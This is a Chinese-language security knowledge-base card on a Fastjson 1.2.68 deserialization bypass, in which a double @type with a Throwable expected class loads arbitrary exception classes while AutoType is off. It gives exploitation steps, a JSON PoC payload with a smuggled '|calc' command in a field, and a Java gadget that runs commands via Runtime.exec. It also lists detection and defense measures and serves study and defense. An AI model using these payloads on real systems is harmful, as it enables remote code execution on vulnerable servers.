---
id: web-java-deser-fastjson-1268-throwable-expectclass-bypass
title: Fastjson 1.2.68 Throwable 期望类双 @type 绕过：AutoType 关闭时加载任意 Throwable 子类
type: scenario
domain: web
path: web/java/deserialization/fastjson
technique: fastjson-1268-throwable-expectclass
tags:
- java
- fastjson
- deserialization
- autotype
- expectclass
- throwable
- exception
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: fastjson <= 1.2.68（原文标题标注；源码分析基于 1.2.68）
verification:
  verified_by: verifier-V919
  verified_at: '2026-11-17T18:39:18+08:00'
  notes: 已对照原文全文与 23 张图逐张核对：ThrowableDeserializer 双 @type（ExpectClass=Throwable）机制、checkAutoType 期望类短路、ViaThrowable getMessage gadget 与 parseObject 序列化触发 getter 均与原文一致；dedup 相对 autocloseable/jdbc-rowset 卡非同链，dedup_review 成立；affected_versions<=1.2.68 来自原文标题。已把变体段『首个 @type 可为 java.lang.Error』修正为需 TypeUtils 基础 mappings 内的 Throwable 类型。未验证点：PoC 未复跑，实测依赖自编写 Throwable gadget。
url: /docs/web/java/deserialization/fastjson/web-java-deser-fastjson-1268-throwable-expectclass-bypass/
draft: false
kb_aliases:
- fastjson Throwable 绕过
- fastjson java.lang.Exception 双 @type
- ThrowableDeserializer 期望类
- fastjson 1.2.68 期望类绕过
- 期望类 exceptClass 绕过
---

## 一句话结论

Fastjson 1.2.68 的 `ThrowableDeserializer` 会在对象第一个 `@type` 为 `java.lang.Exception` 等 Throwable 类型时，把 `Throwable.class` 作为期望类传给 `checkAutoType` 校验对象里第二个 `@type`；由于 `expectClassFlag` 会让 `checkAutoType` 在 AutoType 关闭时也执行类加载，任何继承 `Throwable` 的类都能被加载并反序列化其属性，配合该类 setter/getter 的副作用即可在 AutoType 关闭时完成命令执行。

## 原理

`ParserConfig.checkAutoType(typeName, expectClass, features)` 的期望类逻辑决定了这条链：

- 当 `expectClass` 非空且不是 `Object`、`Serializable`、`Cloneable`、`Closeable`、`EventListener`、`Iterable`、`Collection` 之一时，置 `expectClassFlag = true`；
- 后续 `if (autoTypeSupport || jsonType || expectClassFlag) clazz = TypeUtils.loadClass(typeName, defaultClassLoader, cacheClass);` —— 即 `expectClass` 合法时**不要求 AutoType 开启**就会加载目标类；
- 加载后仅做 `expectClass.isAssignableFrom(clazz)` 类型校验，通过则返回类并写入 `TypeUtils.mappings`；
- 唯一额外限制是拒绝 `ClassLoader`、`javax.sql.DataSource`、`javax.sql.RowSet` 的实现类。

`ParserConfig.getDeserializer` 对 `Throwable` 及其子类使用 `ThrowableDeserializer`。该反序列化器先按对象中第一个 `@type`（例如 `java.lang.Exception`）确定期望类型，再读取对象的第二个 `@type` 作为实际类名 `exClassName`，调用 `checkAutoType(exClassName, Throwable.class, features)`。所以「第一个 `@type` 写 Throwable 类型 + 第二个 `@type` 写任意 Throwable 子类」正好满足期望类短路：类被加载，属性按字段名经 setter 赋值；`parseObject` 路径还会在解析完成后调用 getter，setter/getter 中的危险操作即被执行。

同一机制还有两个延伸：

- 类里声明了具体类型的字段，其嵌套对象中的 `@type` 会以字段声明类型作为期望类做 `isAssignableFrom` 校验，因此只要嵌套类是该字段类型的实现/子类也能被加载（外层不必是 AutoCloseable，只要是任一带期望类上下文的反序列化路径即可）；
- `expectClass` 黑名单只挡了 `Closeable`，没有挡 `AutoCloseable`/`Throwable`（`AutoCloseable` 路径见关联卡）。

## 触发条件

- fastjson 1.2.68 及以下，SafeMode 关闭；
- 不可信 JSON 进入 `JSON.parse`/`parseObject`；
- classpath 中存在继承 `Throwable` 且 setter/getter 带危险副作用（命令执行、JNDI、文件操作等）的类。演示使用自编写类；实战需在目标依赖里找到这样的 Throwable 子类，这是该链的主要限制；
- 目标类不能命中 `ClassLoader`/`DataSource`/`RowSet` 拦截。

## 利用步骤

1. 确认目标 fastjson 版本在 1.2.68 及以下、SafeMode 未开启、`@type` 生效；
2. 在目标 classpath 中寻找或构造「继承 Throwable 且属性访问有危险副作用」的类；
3. 在同一个 JSON 对象中写两个 `@type`：第一个 `java.lang.Exception`（或任意 Throwable 子类），第二个为目标 Throwable 子类，并按字段名填充属性；
4. 若入口是 `parseObject`，getter 会在解析后的序列化阶段被调用；若入口是 `parse`，改用 `$ref` 指向对应属性强制调用 getter（见关联卡）；
5. 用 DNS 请求、延时或命令副作用确认执行。

## PoC

双 `@type` 载荷（演示类 `ViaThrowable extends Exception`，在 `getMessage()` 中执行命令）：

```json
{
  "@type": "java.lang.Exception",
  "@type": "evil.ViaThrowable",
  "domain": "dnslog.example|calc"
}
```

```java
public class ViaThrowable extends Exception {
    private String domain;
    public void setDomain(String domain) { this.domain = domain; }
    @Override
    public String getMessage() {
        try {
            Runtime.getRuntime().exec(new String[]{"cmd", "/c", "ping " + domain});
        } catch (IOException e) {
            return e.getMessage();
        }
        return super.getMessage();
    }
}
```

`parseObject` 解析后对对象做序列化时调用 `getMessage()`，命令执行；DNSLog 收到请求、弹出计算器均验证链已打通。

## 变体与关联

- 第一个 `@type` 用 `java.lang.Exception`、`java.lang.RuntimeException` 等已被 `TypeUtils` 基础 mappings 收录的 Throwable 类型最稳妥；不在白名单/基础 mappings 中的 Throwable 类型可能无法通过首个 `@type` 的 `checkAutoType`。
- 只影响 Throwable 子类，不能直接加载 `JdbcRowSetImpl`、`TemplatesImpl` 等非 Throwable 类；若目标没有任何可利用的 Throwable 子类，该绕过只能是类型加载原语。
- 更宽松、实战更常用的是 `java.lang.AutoCloseable` 期望类（可加载所有实现 `Closeable`/`AutoCloseable` 的 JDK/第三方类，配合文件读写 gadget），见 `web-java-deser-fastjson-1268-autocloseable-expectclass-file-rw`。
- 用 `$ref` 自引用可强制调用已加载对象的 getter（JNDI/SSRF），见 `web-java-deser-fastjson-1268-expectclass-ref-getter-jndi-ssrf`。
- 1.2.80 上 `java.lang.Exception` 期望类仍存在，但利用方式转向 `ThrowableDeserializer` 的 `TypeUtils.cast` 污染 `deserializers` 缓存的两段式绕过，见 `web-java-deser-fastjson-1280-exception-deserializer-cache-bypass`。

## 检测与防御

- 检测：请求体中出现两个 `@type` 且第一个为 `java.lang.Exception`/`java.lang.RuntimeException`/`java.lang.Error` 等 Throwable 类型；第二个 `@type` 为业务中不可能出现在 JSON 里的异常类名；紧随其后的字段名与目标类属性一致。
- 防御：升级 fastjson 并开启 SafeMode（`ParserConfig.getGlobalInstance().setSafeMode(true)`）；对 `@type` 使用 accept 白名单；禁止不可信 JSON 直接走 AutoType 路径；排查 classpath 中继承 Throwable 且属性访问有副作用的类（日志格式化、模板渲染、JNDI 包装等）。
